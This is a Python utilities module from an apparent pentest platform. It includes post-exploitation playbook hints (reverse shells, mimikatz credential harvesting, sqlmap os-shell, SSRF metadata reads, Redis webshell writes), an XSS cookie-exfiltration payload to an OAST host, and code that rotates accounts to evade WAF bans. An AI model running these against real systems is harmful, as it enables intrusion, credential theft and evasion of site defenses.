# -*- coding: utf-8 -*-
# SPDX-License-Identifier: AGPL-3.0-or-later
# Copyright (c) 2026 VULNCLAW Authors (see README & LICENSE)
# This file is part of VULNCLAW / pentest_platform.
# Licensed under GNU Affero General Public License v3.0 or later.

# core/utils.py
"""
统一工具函数模块 - 精简版
"""
import os
import sys
import json
import time
import random
import asyncio
import hashlib
import aiohttp
import shutil
import socket
import re
import contextvars
import platform
import urllib.parse
import weakref
from pathlib import Path
from contextlib import asynccontextmanager
from functools import lru_cache
from yarl import URL

from vulnclaw.core.settings import settings, PROJECT_CACHE_DIR  # 修改：导入 PROJECT_CACHE_DIR
from vulnclaw.core.logger import audit_suppressed, logger
from typing import Dict, List, Optional, Tuple, Union

MAX_RESPONSE_SIZE = settings.max_response_size_mb * 1024 * 1024

# 响应体分块读取的单块大小（见 _read_capped：aiohttp read(n) 不保证读满 n）
_READ_CHUNK = 65536


class _CIHeaders(dict):
    """大小写不敏感的 header 映射（**仍然是 `dict` 的子类**）。

    事故（2026-11-04 真实靶场跑批发现）：`_read_response` 里 `dict(resp.headers)`
    把 aiohttp 的 ``CIMultiDict``（大小写不敏感）降级成普通 dict。服务端若按 HTTP/1.1
    惯例发**小写**的 ``location:``，则 ``headers.get('Location')`` **恒空** ⇒
    开放重定向引擎拿着一个真 302 却读不到 Location，只能落进
    ``http_engines.py:556`` 的兜底分支：``severity='Low'``，
    ``evidence='响应状态码 302，但 Location 头为空'``。

    实测（``_runtime_cache/tmp/ffr_header_case.json``，Google firing range 三个真实
    302 端点，curl 侧确认响应头原文就是小写）：
        header_keys = ["Alt-Svc","Content-Length","content-type","date",
                       "location","server","x-cloud-trace-context"]
        Location_exact = null      # 用原写法取不到
        location_lower = "http://evil.com"
    同病根的全库读取点 39 处，其中 ``Location`` 9 处、``Set-Cookie`` 6 处。

    为什么是 ``dict`` 子类而不是 ``UserDict``：下游有 80 处
    ``isinstance(resp[2], dict)`` 判据，含 ``tests/test_vulnspec.py:88`` 的硬断言与
    ``core/vulnspec/runner.py:956`` 的显式报错分支；``UserDict`` 是 ``MutableMapping``
    包装、**不是** ``dict`` 的子类 ⇒ 换成它会把这些点全部打断。

    为什么不覆写 ``__eq__``：``tests/test_http_dedup_replay.py:230`` 断言
    ``_dedup_replay(...) == (200, "b4", {})``；只靠 ``dict.__eq__`` 按内容比较才成立。

    存储保留**原始键**（``dict`` 的键视图与 ``.items()`` 不变，归档
    ``_archive_sanitize_headers`` 零改动），查找时再按小写索引兜底。
    """

    def __init__(self, *args, **kwargs):
        super().__init__(*args, **kwargs)
        self._reindex()

    def _reindex(self) -> None:
        self._lower = {str(k).lower(): k for k in super().keys()}

    def _resolve(self, key):
        if not isinstance(key, str):
            return key
        if super().__contains__(key):
            return key
        lower = getattr(self, "_lower", None)
        if lower is None:
            return key
        return lower.get(key.lower(), key)

    def __getitem__(self, key):
        return super().__getitem__(self._resolve(key))

    def get(self, key, default=None):
        try:
            return self[key]
        except KeyError:
            return default

    def __contains__(self, key):
        return super().__contains__(self._resolve(key))

    def __setitem__(self, key, value):
        super().__setitem__(key, value)
        if isinstance(key, str):
            if getattr(self, "_lower", None) is None:
                self._lower = {}
            self._lower[key.lower()] = key

    def __delitem__(self, key):
        resolved = self._resolve(key)
        super().__delitem__(resolved)
        if isinstance(resolved, str) and getattr(self, "_lower", None):
            self._lower.pop(resolved.lower(), None)

    def setdefault(self, key, default=None):
        if key in self:
            return self[key]
        self[key] = default
        return default

    def pop(self, key, *args):
        try:
            return dict.pop(self, self._resolve(key))
        except KeyError:
            if args:
                return args[0]
            raise

    def update(self, *args, **kwargs):
        super().update(*args, **kwargs)
        self._reindex()


_SHARED_SESSION: Optional[aiohttp.ClientSession] = None
_SHARED_SESSION_LOCK = asyncio.Lock()
_LAST_TARGET: Optional[str] = None

# ========== 共享会话租约（2026-10-03） ==========
# 事故背景：`close_shared_session()` 与 `get_shared_session(target=…)` 的"切target"
# 分支都**无条件 close 掉这个模块级全局单例**，而不关心此刻谁正拿着它。
# 真实触发路径（MCP）：`scan_worker` 持共享会话跑**整轮 V100 扫描**（数十分钟），
# 期间客户端任意一个 `tools/call`（scan.api_audit / exploit.verify / scan.deep）
# 走完 `finally: close_shared_session()` 就把 worker 的会话关掉 ⇒ worker 后续所有
# HTTP 抛 `Session is closed` ⇒ 引擎层 `except: audit_suppressed()` 吞掉
# ⇒ **整轮扫描静默变成 0 结果/半截报告**。切 target 分支（`:373`）同理：
# 任何"不同 target 的请求"都会把别人在用的会话抽走。
#
# 修法：租约（引用计数）。
#  1) 持有租约期间，释放端**不真正关闭**，只减计数 ⇒ 互不影响；
#  2) 被"切 target"换下的旧会话若**仍有租约**，进入待关闭队列，
#     等租约归零再关（持有者手里的引用始终有效）；
#  3) 未走租约的既有调用点语义完全不变（计数为 0 时行为与改动前一致）。
_SHARED_SESSION_LEASES = 0
_SESSION_LEASE_LOCK = asyncio.Lock()
_PENDING_CLOSE_SESSIONS: "list[aiohttp.ClientSession]" = []


# 不可作文件名的字符（Windows 最严格：含路径分隔符、盘符、保留字符）
_UNSAFE_FILENAME_CHARS = ('/', '\\', ':', '*', '?', '"', '<', '>', '|')


def validate_safe_filename_fragment(name: str, *, field: str = "name") -> str:
    """校验 `name` 是**安全文件名片段**（fail-closed），否则抛 ValueError。

    2026-10-03 提取为共享工具。此前同一份校验被内联复制在
    `core/mcp_server.py:1651`（`finding.review` 的 P0-4 修复）与
    `code/repo_manager.py::_extract_repo_name`（`..` 逃逸致rmtree 越界删除）两处，
    而 `dashboard/server.py::_load_report` **漏了**——`reports_dir / scan_id`
    直接拼用户可控的 `scan_id`（HTTP 端点可达，且**默认配置**回环绑定+无 token
    即可触发）⇒ 实测 `scan_id="../../../../etc/passwd"` 可读任意文件。
    复制粘贴式的校验必然漏一处，故收敛为唯一函数。

    规则：非空、不含路径分隔符/盘符/`..`/Windows 保留字符、首尾无空白。
    Windows 保留设备名（CON/NUL/COM1…）一并拒绝——它们即使带扩展名也不可创建。
    """
    if not name or name.strip() != name or any(c in name for c in _UNSAFE_FILENAME_CHARS) \
            or ".." in name:
        raise ValueError(
            f"{field} 含非法字符（禁止路径分隔符/盘符/'..'/首尾空白），只允许字母数字与短横/下划线")
    stem = name.split(".")[0].upper()
    if stem in {"CON", "PRN", "AUX", "NUL"} or re.fullmatch(r"(COM|LPT)[1-9]", stem):
        raise ValueError(f"{field} 是 Windows 保留设备名: {name!r}")
    return name


async def kill_subprocess_on_timeout(process) -> None:
    """超时后**终止并回收**子进程（`asyncio.wait_for` 不会替你做这件事）。

    2026-10-03 新增。事故链：`await asyncio.wait_for(process.communicate(), t)`
    超时只抛 `TimeoutError`，**它既不 kill 也不 wait 由调用方创建的进程** ⇒
    ① 子进程继续在后台跑（孤儿进程，大仓库扫描时占 CPU/内存）；
    ② 它**仍持有输出文件句柄** ⇒ 调用方 `finally` 里的 `os.unlink` /
    `shutil.rmtree` 在 **Windows 上必然失败**（`WinError 32` / 静默失败）
    ⇒ 临时目录逐轮泄漏；且 semgrep 适配器里那个 `PermissionError` 会在
    `finally` 中**替换掉**原本要抛的 `TimeoutError`，把真实原因掩盖成
    "权限错误"，排障方向被带偏。

    必须 `kill()` 后再 `await wait()`：不 wait 的话句柄可能仍未释放，
    清理依旧失败。整段对已退出进程幂等。
    """
    if process is None or process.returncode is not None:
        return
    try:
        process.kill()
    except (ProcessLookupError, OSError):
        pass  # 已退出/无权限，交给 wait 判定
    try:
        await process.wait()
    except Exception:  # noqa: BLE001 - 回收失败不得上抛（这是超时清理路径）
        audit_suppressed()


@asynccontextmanager
async def shared_session_lease(target: Optional[str] = None):
    """共享会话的**租约**用法（取代"get完再在 finally 里 close"）。

    只有最后一个租约释放时才真正关闭会话。用于"长耗时后台任务 + 短请求"
    混跑的场景（MCP 正是如此），避免短请求把长任务的会话关掉。
    """
    global _SHARED_SESSION_LEASES
    async with _SESSION_LEASE_LOCK:
        _SHARED_SESSION_LEASES += 1
    try:
        yield await get_shared_session(target)
    finally:
        async with _SESSION_LEASE_LOCK:
            _SHARED_SESSION_LEASES = max(0, _SHARED_SESSION_LEASES - 1)
            last = _SHARED_SESSION_LEASES == 0
        if last:
            await close_shared_session()


async def _close_if_unleased(session) -> None:
    """仅在**无活跃租约**时关闭；否则记账，等租约归零后由 release 收尾。"""
    global _PENDING_CLOSE_SESSIONS
    if session is None or session.closed:
        return
    if _SHARED_SESSION_LEASES > 0:
        _PENDING_CLOSE_SESSIONS.append(session)
        return
    try:
        await session.close()
    except Exception:  # noqa: BLE001 - 关会话失败绝不外抛（收尾路径）
        audit_suppressed()

# 漏洞大类映射：早停机制按“大类”而非整参数生效，
# 避免同参数上 XSS 被确认后把 SQLi/SSTI/LFI/CMDi 等正交漏洞大类一并误杀。
_VULN_CATEGORY_RULES = (
    ('xss', 'xss'),
    ('sqli', 'sqli'), ('sql注入', 'sqli'),
    ('ssti', 'ssti'), ('模板', 'ssti'), ('el_injection', 'ssti'), ('ssi', 'ssti'),
    ('lfi', 'lfi'), ('path_traversal', 'lfi'), ('traversal', 'lfi'),
    ('文件包含', 'lfi'), ('file_include', 'lfi'),
    ('cmdi', 'cmdi'), ('command', 'cmdi'), ('rce', 'cmdi'), ('命令', 'cmdi'),
    ('nosql', 'nosql'),
    ('ldap', 'ldap'),
    ('ssrf', 'ssrf'),
    ('xxe', 'xxe'),
    ('deser', 'deser'), ('反序列化', 'deser'), ('fastjson', 'deser'), ('jackson', 'deser'),
    ('redirect', 'redirect'), ('开放重定向', 'redirect'),
    ('cors', 'cors'),
    ('leak', 'info'), ('泄露', 'info'), ('info', 'info'),
    # 2026-10-22 R20 补：以下族在表内漏归类 ⇒ vuln_category 落到 'misc'，
    # 而早停闸门对 misc 一律生效 ⇒ 同参数上任意 High/Critical 确认后，
    # idor/jwt/file_upload/struts2_ognl 等正交专项全被误杀
    # （R20 日志 L1793-1796 method×4、L2273-2275 file×3 实证）。
    ('idor', 'idor'), ('越权', 'idor'),
    ('jwt', 'jwt'),
    ('file_upload', 'file_upload'), ('上传', 'file_upload'),
    ('ognl', 'ognl'), ('struts', 'ognl'), ('spel', 'ognl'),
)


def vuln_category(name: str) -> str:
    """将引擎名/漏洞类型归到粗略大类，供早停时不跨类互相阻塞。"""
    n = (name or '').lower()
    for needle, cat in _VULN_CATEGORY_RULES:
        if needle in n:
            return cat
    return 'misc'


# ============================================================
# 后渗透行动卡（2026-10-19，超级安全员路线后渗透阶段最小闭环）
# ============================================================
# 背景：finding 被确认（verdict=confirm/likely）后流程即终止，缺少
# "确认之后该做什么"的行动指引。本节提供**纯计划产出**（不执行任何动作）：
# 按漏洞类型关键词分派 playbook 模板，附加到 finding 的
# finding["post_exploit"] = {"template": ..., "steps": [...]}。
# 设计红线：
#   ① 数据表驱动 —— 模板全是常量，分派只走关键词匹配（与 _VULN_CATEGORY_RULES
#     同风格），新增模板族 = 加一行表项 + 一份模板，不新增分支；
#   ② 纯函数、纯内存 —— 不发请求、不写文件、不碰任何执行面，调用方可以
#     放心用 try/except fail-open 包裹（orchestrator._add_finding 第 4 阶段）；
#   ③ 输入原样返回 —— 非 dict / 空 type 一律回默认模板，绝不抛异常。
#
# risk 等级（与任务书对齐）：read=只读取证 / execute=执行型动作 / persist=落点留痕。
_RISK_READ, _RISK_EXECUTE, _RISK_PERSIST = "read", "execute", "persist"

# 每个模板族：(关键词元组, 模板名, 步骤列表)。步骤 = {action, tool_hint, risk}。
# 关键词全部小写，匹配时对 finding["type"] 做 lower() 后做子串命中（首条命中即用）。
_POST_EXPLOIT_PLAYBOOKS: List[Tuple[Tuple[str, ...], str, List[Dict[str, str]]]] = (
    # -- SQLi / 注入族 ------------------------------------------------
    (
        ("sqli", "sql注入", "sql_injection"),
        "sqli_post_exploit",
        (
            {"action": "数据提取：枚举库/表/列并 dump 关键表（users/creds 优先）",
             "tool_hint": "sqlmap --dump -T users -D webapp；手工 union/select 分页",
             "risk": _RISK_READ},
            {"action": "写文件落点探测：secure_file_priv 允许时导出文件验证可写目录",
             "tool_hint": "sqlmap --file-write/--file-dest；SELECT ... INTO OUTFILE",
             "risk": _RISK_PERSIST},
            {"action": "os-shell 评估：确认 DBA 权限与堆叠查询后获取命令执行",
             "tool_hint": "sqlmap --os-shell；xp_cmdshell（MSSQL）",
             "risk": _RISK_EXECUTE},
            {"action": "留证：导出 dump 样本与命令回显截图，标注影响面",
             "tool_hint": "sqlmap --dump 输出存档；证据目录 _runtime_cache/evidence/",
             "risk": _RISK_PERSIST},
        ),
    ),
    # -- LFI / 文件包含族 ----------------------------------------------
    (
        ("lfi", "文件包含", "path_traversal", "traversal", "目录穿越"),
        "lfi_post_exploit",
        (
            {"action": "敏感文件清单逐项拉取：win.ini / boot.ini / /etc/passwd / "
                      "/etc/shadow（权限允许时）",
             "tool_hint": "ffuf + LFI 字典；curl 逐项验证",
             "risk": _RISK_READ},
            {"action": "日志投毒链验证：User-Agent 写入 access.log 后包含日志文件",
             "tool_hint": "nc/curl 注入 UA + LFI 点读 /var/log/apache2/access.log",
             "risk": _RISK_PERSIST},
            {"action": "php://filter 链读取源码：base64 编码绕过执行限制",
             "tool_hint": "php://filter/convert.base64-encode/resource=index.php",
             "risk": _RISK_READ},
            {"action": "会话/配置文件读取：session save path 与应用配置定位凭据",
             "tool_hint": "LFI 点读 /var/lib/php/sessions/sess_*、config.php",
             "risk": _RISK_READ},
        ),
    ),
    # -- RCE / 命令注入族 ----------------------------------------------
    (
        ("rce", "命令注入", "cmdi", "command", "代码执行", "反序列化", "deser", "ssti"),
        "rce_post_exploit",
        (
            {"action": "反弹 shell 候选生成：按目标环境备 bash/python/nc/powershell 变体",
             "tool_hint": "revshells 生成器；nc -lvnp PORT 监听待命（仅演练时启用）",
             "risk": _RISK_EXECUTE},
            {"action": "内网存活探测：对同网段常见网关/网段做 ICMP/端口探活",
             "tool_hint": "fping 192.168.x.0/24；nmap -sn；以 webshell 所在主机为跳板",
             "risk": _RISK_READ},
            {"action": "凭据搜集：抓取内存凭据、配置文件、history 与密钥文件",
             "tool_hint": "mimikatz（Windows 域内）/ ls -la ~/.ssh / env / cat *.conf",
             "risk": _RISK_READ},
            {"action": "持久化评估（报告口径）：列出可用的计划任务/服务/密钥落点",
             "tool_hint": "schtasks / crontab -l / systemd unit 检查（仅记录，不落盘）",
             "risk": _RISK_PERSIST},
        ),
    ),
    # -- SSRF 族 --------------------------------------------------------
    (
        ("ssrf", "url跳转", "url_fetch"),
        "ssrf_post_exploit",
        (
            {"action": "内网端口探测：借 SSRF 点扫 127.0.0.1 与内网常见端口",
             "tool_hint": "gopher://ssrf-map；dict://127.0.0.1:6379/info",
             "risk": _RISK_READ},
            {"action": "云元数据读取：169.254.169.254 凭据/实例身份获取",
             "tool_hint": "curl http://169.254.169.254/latest/meta-data/；SSRF+302 跳转绕过",
             "risk": _RISK_READ},
            {"action": "Redis 未授权验证：6379 未授权时尝试写 crontab/webshell 落点评估",
             "tool_hint": "gopherus 生成 gopher payload；redis-cli -h 内网IP",
             "risk": _RISK_EXECUTE},
            {"action": "内网服务指纹：对开放端口做 http banner 识别，定位下一跳",
             "tool_hint": "SSRF 点 + file:///proc/net/tcp；nmap 内网段",
             "risk": _RISK_READ},
        ),
    ),
    # -- IDOR / 越权族 --------------------------------------------------
    (
        ("idor", "越权", "unauthorized", "authz", "权限"),
        "idor_post_exploit",
        (
            {"action": "横向 ID 遍历采样：替换 user_id/order_id 确认可访问他人数据",
             "tool_hint": "多角色矩阵脚本遍历 id=1..N（限采样 20 条）",
             "risk": _RISK_READ},
            {"action": "权限矩阵采样：多角色账号 × 关键接口交叉比对（admin/普通/游客）",
             "tool_hint": "矩阵脚本对比 200/403 差异；记录越权接口清单",
             "risk": _RISK_READ},
            {"action": "敏感数据影响面评估：统计可越权读取的字段类型（PII/订单/凭据）",
             "tool_hint": "响应体 diff 脚本；导出样本脱敏后留证",
             "risk": _RISK_PERSIST},
        ),
    ),
    # -- XSS 族 ----------------------------------------------------------
    (
        ("xss", "跨站脚本", "dom_xss", "html_injection"),
        "xss_post_exploit",
        (
            {"action": "会话劫持验证：确认 cookie 无 HttpOnly 后用 payload 读取会话",
             "tool_hint": "document.location='//OAST/?c='+document.cookie；Firefox 接管复现",
             "risk": _RISK_EXECUTE},
            {"action": "打点建议：演练环境部署 beacon 记录命中（生产仅输出建议）",
             "tool_hint": "自建 XSS 平台 / blueprint；payload 带 X-Ref 标记便于溯源",
             "risk": _RISK_PERSIST},
            {"action": "keylogger/钓鱼场景评估（报告口径）：记录可行性与影响",
             "tool_hint": "keylogger payload 本地验证；截图留证",
             "risk": _RISK_PERSIST},
        ),
    ),
)

# 通用兜底模板：复核 → 扩散 → 留证（三步）
_DEFAULT_PLAYBOOK_STEPS: List[Dict[str, str]] = (
    {"action": "复核：换请求形态（GET/POST/编码变体）二次验证漏洞稳定性",
     "tool_hint": "curl 重放 + http.probe 原语；对比响应差异",
     "risk": _RISK_READ},
    {"action": "扩散：同类参数/端点批量探测，确认影响范围",
     "tool_hint": "active_scan 扫全站同型参数；记录命中清单",
     "risk": _RISK_READ},
    {"action": "留证：归档请求/响应原文与截图，写明业务影响",
     "tool_hint": "证据目录 _runtime_cache/evidence/；报告模板引用",
     "risk": _RISK_PERSIST},
)


def _playbook_for_type(vuln_type: str) -> Tuple[str, List[Dict[str, str]]]:
    """按 type 关键词查 playbook 表；未命中回默认模板。纯查表，无副作用。"""
    n = (vuln_type or "").lower()
    for needles, name, steps in _POST_EXPLOIT_PLAYBOOKS:
        for needle in needles:
            if needle in n:
                return name, list(steps)
    return "default_post_exploit", list(_DEFAULT_PLAYBOOK_STEPS)


def attach_post_exploit_playbook(finding: Dict) -> Dict:
    """为（已确认的）finding 附加后渗透行动卡：finding["post_exploit"]。

    纯内存计划产出 —— 不执行任何动作、不发请求、不写盘。按 finding["type"]
    关键词从 _POST_EXPLOIT_PLAYBOOKS 数据表分派模板；非 dict / 异常输入
    一律走默认模板或原样返回，绝不抛异常（调用方 fail-open 接线的前提）。

    Returns:
        传入的 finding 本身（便于内联调用）；成功时新增
        finding["post_exploit"] = {"template": <模板名>, "steps": [...]}，
        每步为 {"action", "tool_hint", "risk"}（risk ∈ read/execute/persist）。
    """
    try:
        if not isinstance(finding, dict):
            return finding
        # 已有行动卡则不覆盖（幂等；判重合并路径可能二次进入）
        if "post_exploit" in finding:
            return finding
        template, steps = _playbook_for_type(str(finding.get("type") or ""))
        finding["post_exploit"] = {"template": template, "steps": steps}
    except Exception:  # noqa: BLE001 - 行动卡生成失败绝不影响 finding 本体
        audit_suppressed()
    return finding

# ============================================================
# 浏览器指纹头（2026-09-25，指纹型 WAF 对抗）
# ============================================================
# 背景：pornbox WAF 对"薄请求头"（只有 UA+Accept+Accept-Language）直接判脚本并 429
# （与速率无关，见 recon.py:2411 / core/utils.py:921 实证；降速治不了）。补齐真实
# 浏览器全套请求头，让每个请求看起来像正常 Chrome，从根上消除该指纹。
_BROWSER_FP_HEADERS = {
    "Accept-Encoding": "gzip, deflate, br",
    "Connection": "keep-alive",
    "Upgrade-Insecure-Requests": "1",
    "Sec-Fetch-Site": "same-origin",
    "Sec-Fetch-Mode": "navigate",
    "Sec-Fetch-User": "?1",
    "Sec-Fetch-Dest": "document",
    "Sec-CH-UA": '"Chromium";v="121", "Not(A:Brand";v="24", "Google Chrome";v="121"',
    "Sec-CH-UA-Mobile": "?0",
    "Sec-CH-UA-Platform": '"Windows"',
    "Priority": "u=0, i",
}


def _enrich_browser_fingerprint(headers: dict, url: str) -> None:
    """setdefault 补齐浏览器指纹头；并动态设同源 Referer（真实浏览器行为）。

    只在 key 缺失时补，绝不覆盖调用方已显式指定的头（如 API 请求自身的 Accept）。
    """
    for k, v in _BROWSER_FP_HEADERS.items():
        headers.setdefault(k, v)
    try:
        _o = urllib.parse.urlparse(url or "")
        if _o.scheme and _o.netloc:
            headers.setdefault("Referer", f"{_o.scheme}://{_o.netloc}/")
    except Exception:  # noqa: BLE001 - 指纹补全失败绝不影响请求
        pass


_identity_rot_idx = 0


def rotate_shared_identity() -> None:
    """429 时尽量切到另一个已登录角色（user1/user2…），让 WAF 见到的来源身份变化，
    逃避按单账户累积的限流/封禁。最佳努力：角色 <2 或任何异常都静默 no-op。

    注意：仅影响下次启动的扫描（当前运行进程已加载模块，不受本文件改动影响）。
    """
    global _identity_rot_idx
    try:
        from vulnclaw.core.auth.session_manager import get_session_manager
        sm = get_session_manager()
        roles = list(sm.sessions.keys())
        if len(roles) < 2:
            return
        _identity_rot_idx = (_identity_rot_idx + 1) % len(roles)
        nxt = roles[_identity_rot_idx]
        sm.apply_role_to_shared_session(_SHARED_SESSION, nxt)
    except Exception:  # noqa: BLE001 - 轮换失败绝不影响主流程
        pass


# ============================================================
# 文件锁（用于跨进程写入保护）
# ============================================================
try:
    import portalocker
    HAS_PORTALOCKER = True
except ImportError:
    HAS_PORTALOCKER = False
    logger.debug("⚠️ portalocker 未安装，文件写入无跨进程锁保护。安装: pip install portalocker")


# ============================================================
# Cookie 文件路径管理（修改：统一存于 _runtime_cache/cookies/）
# ============================================================
COOKIE_DIR = Path(PROJECT_CACHE_DIR) / "cookies"

def _get_cookie_file_path(domain: str) -> Path:
    """获取目标专属的 Cookie 文件路径"""
    COOKIE_DIR.mkdir(parents=True, exist_ok=True)
    return COOKIE_DIR / f"{domain}.json"


# ============================================================
# Cookie 静态加密（防磁盘明文泄露；Windows DPAPI，跨平台优雅降级）
# ============================================================
# 落盘的登录态是高价值目标：明文 cookie 文件一旦被同机进程/备份读取即等于
# 会话泄露。Windows 用 DPAPI（当前用户密钥，无需自管密钥）加密；非 Windows
# 或加密失败保持明文（兼容优先），由调用方日志提示。
_COOKIE_ENVELOPE_KEY = "__vulnclaw_encrypted__"


def _dpapi(data: bytes, protect: bool) -> Optional[bytes]:
    """Windows DPAPI 加/解密（当前用户范围）；非 Windows/失败返回 None。"""
    if platform.system() != "Windows":
        return None
    try:
        import ctypes
        from ctypes import wintypes

        class _BLOB(ctypes.Structure):
            _fields_ = [("cbData", wintypes.DWORD),
                        ("pbData", ctypes.POINTER(ctypes.c_char))]

        crypt32 = ctypes.windll.crypt32
        kernel32 = ctypes.windll.kernel32
        _buf = ctypes.create_string_buffer(data, len(data))
        blob_in = _BLOB(len(data), ctypes.cast(_buf, ctypes.POINTER(ctypes.c_char)))
        blob_out = _BLOB()
        _fn = crypt32.CryptProtectData if protect else crypt32.CryptUnprotectData
        if not _fn(ctypes.byref(blob_in), None, None, None, None, 0,
                   ctypes.byref(blob_out)):
            return None
        try:
            return ctypes.string_at(blob_out.pbData, blob_out.cbData)
        finally:
            kernel32.LocalFree(blob_out.pbData)
    except Exception:  # noqa: BLE001
        return None


_COOKIE_KEY_FILE = ".vulnclaw_cookie.key"


def _cookie_key_path() -> Path:
    """跨平台 Fernet 密钥文件路径（与 cookie 同目录）。"""
    COOKIE_DIR.mkdir(parents=True, exist_ok=True)
    return COOKIE_DIR / _COOKIE_KEY_FILE


def _get_fernet():
    """取 Fernet 实例 —— **非 Windows** 的 cookie 加密后端。失败一律返回 None ⇒ 降级明文。

    · 密钥首次使用时随机生成并落盘；尽力收紧权限（POSIX 0600；Windows 的 chmod 语义有限，
      仅尽力而为）。
    · ⚠️ 密钥文件丢失 = 已加密 cookie 不可恢复（与 DPAPI 换用户同理），属预期取舍。
    · 依赖 `cryptography`；未安装/失败返回 None，**绝不硬失败**。
    """
    try:
        from cryptography.fernet import Fernet
    except Exception:  # noqa: BLE001
        logger.debug("suppressed exception (cookie fernet import)")
        return None
    path = _cookie_key_path()
    try:
        if path.exists():
            key = path.read_bytes().strip()
        else:
            key = Fernet.generate_key()
            fd = os.open(str(path), os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
            try:
                os.write(fd, key)
            finally:
                os.close(fd)
        try:
            if os.name == "posix":
                os.chmod(path, 0o600)
        except Exception:  # noqa: BLE001
            pass
        return Fernet(key)
    except Exception as exc:  # noqa: BLE001
        logger.debug(f"Cookie 加密密钥不可用（降级明文）: {exc}")
        return None


def encode_cookie_store(data: Dict) -> Dict:
    """把 cookie 字典编码为落盘形态。

    优先级：Windows DPAPI → 跨平台 Fernet（开关 `settings.cookie_store_encrypt`）→ 明文。
    Fernet 与 DPAPI **复用同一个** `__vulnclaw_encrypted__` 信封 ⇒ 解码侧无需区分平台。
    """
    try:
        import base64
        raw = json.dumps(data, ensure_ascii=False).encode("utf-8")
        sealed = _dpapi(raw, protect=True)
        if sealed:
            return {_COOKIE_ENVELOPE_KEY: base64.b64encode(sealed).decode("ascii")}
        if settings.cookie_store_encrypt:
            f = _get_fernet()
            if f is not None:
                return {_COOKIE_ENVELOPE_KEY: base64.b64encode(f.encrypt(raw)).decode("ascii")}
    except Exception:  # noqa: BLE001
        logger.debug("suppressed exception (cookie encrypt)")
    return data


def decode_cookie_store(data) -> Dict:
    """解码落盘 cookie 形态：密文信封自动解密；明文（历史/降级）原样返回。

    解密按 ① DPAPI → ② Fernet 顺序尝试。**注意 ② 不受开关控制**：否则一旦把开关关掉，
    历史密文会立刻解不开 ⇒ 返回 {} ⇒ **登录态全丢**（不可逆），故解密永远两条路都试。
    """
    if not isinstance(data, dict):
        return {}
    sealed = data.get(_COOKIE_ENVELOPE_KEY)
    if not isinstance(sealed, str) or len(data) != 1:
        return data
    try:
        import base64
        blob = base64.b64decode(sealed)
    except Exception as e:  # noqa: BLE001
        logger.warning(f"⚠️ Cookie 密文解析失败（base64）: {e}")
        return {}
    raw = _dpapi(blob, protect=False)
    if raw is None:
        f = _get_fernet()
        if f is not None:
            try:
                raw = f.decrypt(blob)
            except Exception:  # noqa: BLE001 - 可能是 DPAPI 密文，交给下面统一告警
                raw = None
    if raw is None:
        logger.warning("⚠️ Cookie 密文解密失败（非本机/非当前用户/密钥丢失？），忽略该文件")
        return {}
    try:
        parsed = json.loads(raw.decode("utf-8"))
        return parsed if isinstance(parsed, dict) else {}
    except Exception as e:  # noqa: BLE001
        logger.warning(f"⚠️ Cookie 密文解析失败: {e}")
        return {}


def _atomic_write_json(file_path: Path, data: Dict) -> bool:
    """原子写入 JSON 文件：先写 .tmp，再 rename；自动创建备份。"""
    try:
        # 唯一 tmp 名（含 PID）：多进程并发写同一文件时不抢同一 tmp，
        # 避免 Windows 上 os.replace 前 tmp 被他人占用导致 WinError 32。
        tmp_path = file_path.with_name(f"{file_path.name}.{os.getpid()}.tmp")
        bak_path = file_path.with_suffix('.json.bak')
        # 先备份现有文件（如果存在）
        if file_path.exists():
            try:
                shutil.copy2(file_path, bak_path)
            except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                audit_suppressed()
        # 写入临时文件
        with open(tmp_path, 'w', encoding='utf-8') as f:
            if HAS_PORTALOCKER:
                try:
                    portalocker.lock(f, portalocker.LOCK_EX)
                    json.dump(data, f, indent=2, ensure_ascii=False)
                    f.flush()
                    os.fsync(f.fileno())
                    portalocker.unlock(f)
                except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                    # portalocker.unlock 异常时 flush+fsync 仍已完成，fallback 不丢失
                    try:
                        f.flush()
                        os.fsync(f.fileno())
                    except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                        audit_suppressed()
            else:
                json.dump(data, f, indent=2, ensure_ascii=False)
                f.flush()
                os.fsync(f.fileno())
        # 原子替换
        tmp_path.replace(file_path)
        return True
    except Exception as e:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
        logger.error(f"原子写入失败: {e}")
        # 尝试从备份恢复
        try:
            bak_path = Path(str(file_path) + '.bak') if file_path.suffix != '.bak' else file_path.with_suffix('.json.bak')
            if bak_path.exists():
                shutil.copy2(bak_path, file_path)
        except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
            audit_suppressed()
        return False


# ============================================================
# 共享会话管理
# ============================================================
#: 记录"这个会话是在哪个事件循环里创建的"（2026-10-20 修复）。
#:
#: 病灶（实测复现）：aiohttp 的 ClientSession/TCPConnector **绑定创建它的事件循环**。
#: 而 _SHARED_SESSION 是模块级单例 —— 一旦代码在**不同的事件循环**里复用它
#: （典型场景：测试里连续多次 asyncio.run、某些脚本/multi-loop 调用点），
#: 每次请求都会撞 `RuntimeError: Event loop is closed`，被 _http_request 吞成
#: `(0, "[REQUEST-FAILED] Network error: Event loop is closed", {})`
#: ⇒ 第二次调用起全部静默失败。复现脚本输出：
#:    CALL1 (200, 'alive', {...})
#:    CALL2 (0, '[REQUEST-FAILED] Network error: Event loop is closed', {})
#: 而 `_SHARED_SESSION.closed` 仍是 False ⇒ 旧判据（只看 closed）永远发现不了。
#:
#: 修法：懒记录创建时的 loop，复用时校验 **同一 loop 且该 loop 仍活着**；
#: 不成立则视为"需要重建"，走既有 slow path（内含双检与租约处理）。
#: 语义安全：loop 已关时该会话本就不可用，重建只会让请求重新可用，不会丢状态。
_SESSION_LOOP: "object | None" = None


def _session_loop_alive(session) -> bool:
    """会话所绑定的 loop 是否仍是**当前正在运行**的那个（不是则必须重建）。"""
    try:
        loop = _SESSION_LOOP
        if loop is None:
            return True          # 未记录（旧会话/测试替身）⇒ 不阻断既有语义
        if getattr(loop, "is_closed", lambda: False)():
            return False
        try:
            cur = asyncio.get_running_loop()
        except RuntimeError:
            return False         # 无运行中的 loop ⇒ 不能在此复用它
        return cur is loop
    except Exception:  # noqa: BLE001 - 判定函数不得抛，失败时不阻断（保旧行为）
        return True


async def get_shared_session(target: Optional[str] = None) -> aiohttp.ClientSession:
    """创建或返回共享的 aiohttp ClientSession，支持动态更新Cookie。

    性能优化（瓶颈2）：
